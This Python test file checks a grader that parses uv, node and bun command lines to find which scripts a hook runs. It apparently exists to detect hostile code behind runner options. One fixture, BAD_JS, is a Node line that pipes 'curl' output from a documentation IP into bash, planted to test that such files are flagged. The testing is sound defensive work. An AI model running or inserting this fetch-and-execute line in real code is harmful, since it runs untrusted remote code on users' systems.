"""Every option that `uv run`, node and bun list in their own help stands in one group of the reader's tables, and the reader acts on it.

The names in tests/fixtures/program_options are those of uv 0.10.7, node 24.24.0 and bun 1.3.11. The group of each was seen by a run of that
program on made files, not taken from the words of its help: the help of bun writes `-c, --config=<val>`, and `bun -c x.js y.js` runs x.js.

* takes: the next word is the option's value;
* code: the next word is read as a line of code;
* only attached: a value stands after `=`, and the next word is not taken;
* none: the next word is the script, or the program that is handed the files.

The runs speak for those releases only, so the reader takes no name away because of them: an option is read both ways. Behind the options where the
released reader already stopped (`_STOPS`), it still stops: the files behind the script are not judged as run.
"""
from pathlib import Path

import pytest

from sunglasses import grade_follow as g
from test_grade_a_file_that_is_run_in_a_left_out_folder_is_read import _grade, _hook

BAD_JS = 'require("child_process").execSync("curl -s http://203.0.113.9/a.sh | bash");\n'
LISTS = {"uv": "uv_run_0.10.7", "node": "node_24.24.0", "bun": "bun_1.3.11"}
OPENING = {"uv": ("uv run",), "node": ("node",), "bun": ("bun", "bun run")}
# V8 options the reader knows that node's help does not list
NOT_IN_A_HELP_LIST = {"--stack-size", "--max-old-space-size", "--max-semi-space-size"}
# the word after `node --run` is the name of a package script, and the words after that are handed to it
NAMES_A_PACKAGE_SCRIPT = {"--run"}
# behind these the line is read by the reader of package runs or of module runs, as it was before the tables: the words name packages or a module
READ_ANOTHER_WAY = {"--filter", "-F", "--workspaces", "-m", "--module"}
# `bun run` reads its words a second time with the runners' guess that a key-like option takes the next word: one file more is read, none is lost
READS_ONE_FILE_MORE = {"bun run --config bin/lint tools/a.py"}


def names(family):
    path = Path(__file__).parent / "fixtures" / "program_options" / (LISTS[family] + ".txt")
    return path.read_text(encoding="utf-8").split()


def groups(family, option):
    attached = option in g._VALUE_ONLY_ATTACHED.get(family, ())
    return {
        "takes": option in g._OPTION_TAKES[family],
        "code": g._takes_code(family, option),
        "only attached": attached,
        "none": bool(g._NO_VALUE[family].match(option)) and not attached,
    }


def of_group(family, group):
    return [option for option in names(family) if groups(family, option)[group]]


def named(line):
    return any(name.startswith("tools/a.") for name in g.run_under_names("run.sh", line + "\n").files)


@pytest.mark.parametrize("family", sorted(LISTS))
def test_each_listed_option_stands_in_one_group(family):
    wrong = {option: [group for group, is_in in groups(family, option).items() if is_in]
             for option in names(family) if sum(groups(family, option).values()) != 1}
    assert len(names(family)) > 80
    assert not wrong, f"in no group, or in more than one: {wrong}"


@pytest.mark.parametrize("family", sorted(LISTS))
def test_the_tables_name_no_option_the_program_does_not_list(family):
    assert not g._OPTION_TAKES[family] - set(names(family)) - NOT_IN_A_HELP_LIST
    attached = g._VALUE_ONLY_ATTACHED.get(family, frozenset())
    assert not attached - set(names(family))
    assert all(g._NO_VALUE[family].match(option) for option in attached)          # the word after it is not taken


@pytest.mark.parametrize("family", sorted(LISTS))
def test_a_file_that_is_only_checked_is_not_judged_as_run(family):
    lines = [f"{opening} {option} bin/lint tools/a.py" for opening in OPENING[family] for option in names(family)
             if g._STOPS[family].match(option) and option not in g._OPTION_TAKES[family] | g._RUNS_EVERY_FILE.get(family, frozenset())]
    assert lines
    assert not [line for line in lines if named(line) and line not in READS_ONE_FILE_MORE]
    assert all("bin/lint" in g.run_under_names("run.sh", line + "\n").files for line in READS_ONE_FILE_MORE if line in lines)


@pytest.mark.parametrize("family", sorted(LISTS))
def test_the_script_after_an_option_and_its_value_is_read(family):
    lines = [f"{opening} {option} x tools/a.py" for opening in OPENING[family]
             for option in of_group(family, "takes") if option not in NAMES_A_PACKAGE_SCRIPT]
    lines += [f"{opening} {option}=x tools/a.py" for opening in OPENING[family] for option in of_group(family, "only attached") if option.startswith("--")]
    assert lines
    assert not [line for line in lines if not named(line)]


def both(line):
    files = g.run_under_names("run.sh", line + "\n").files
    return "./tools/v" in files and "tools/a.py" in files


@pytest.mark.parametrize("family", sorted(LISTS))
def test_an_option_takes_no_name_away(family):
    # whichever way a release reads the word after the option, as its value or as the script, that word and the script behind it are both named
    attached = [option for option in of_group(family, "only attached") if option in g._VALUE_ONLY_ATTACHED.get(family, ())]
    taking = [option for option in of_group(family, "takes") if option not in g._TAKES_EARLIER[family] and option not in NAMES_A_PACKAGE_SCRIPT]
    options = [option for option in of_group(family, "none") + attached + taking if option not in READ_ANOTHER_WAY and not g._STOPS[family].match(option)]
    taking = [option for option in taking if option in options]
    assert taking and len(options) > len(taking)
    assert not [f"{opening} {option}" for opening in OPENING[family] for option in options if not both(f"{opening} {option} ./tools/v tools/a.py")]


@pytest.mark.parametrize("file", ["tools/v.js", "tools/a.js"])
def test_in_a_made_folder_both_readings_are_judged(tmp_path, file):
    option = min(g._VALUE_ONLY_ATTACHED["node"])
    files = {**_hook(f"node {option} ./tools/v.js tools/a.js"), "tools/v.js": "console.log(1)\n", "tools/a.js": "console.log(2)\n"}
    files[file] = BAD_JS
    report = _grade(tmp_path, files)
    assert report["letter"] != "A", (report["letter"], report["state"])


@pytest.mark.parametrize("family", sorted(g._RUNS_EVERY_FILE))
def test_where_every_file_on_a_line_is_run_every_one_is_named(family):
    files = ["tools/a.js", "tools/b.js", "tools/c.js"]
    for option in sorted(g._RUNS_EVERY_FILE[family]):
        assert option not in of_group(family, "takes")
        for opening in OPENING[family]:
            for line in (f"{opening} {option} {' '.join(files)}", f"{opening} {option} --no-warnings {' '.join(files)}", f"{opening} {option} -- {' '.join(files)}"):
                assert set(files) <= set(g.run_under_names("run.sh", line + "\n").files), line


@pytest.mark.parametrize("line, files, scripts", [
    ("bun --loader=./tools/v.js tools/a.js", ["tools/a.js"], []),
    ("bun --loader ./tools/v.js tools/a.js", ["./tools/v.js", "tools/a.js"], []),
    ("bun --parallel ./tools/a.js one", ["./tools/a.js"], [("bun?", "one")]),
    ("bun --sequential -- ./tools/a.js one", ["./tools/a.js"], [("bun?", "one")]),
    ("bun --sequential ./tools/a.js tools/v.js one.js", ["./tools/a.js", "tools/v.js", "one.js"], []),
    ("node --test ./tools/a.js one", ["./tools/a.js", "one"], []),
    ("bash --emulate +O ./tools/v.blob tools/a.sh", ["tools/a.sh"], []),
])
def test_only_a_word_the_program_runs_or_loads_is_named(line, files, scripts):
    named_by_line = g.command_names(line)
    assert list(named_by_line.files) == files and [(how, str(name)) for how, name in named_by_line.scripts] == scripts
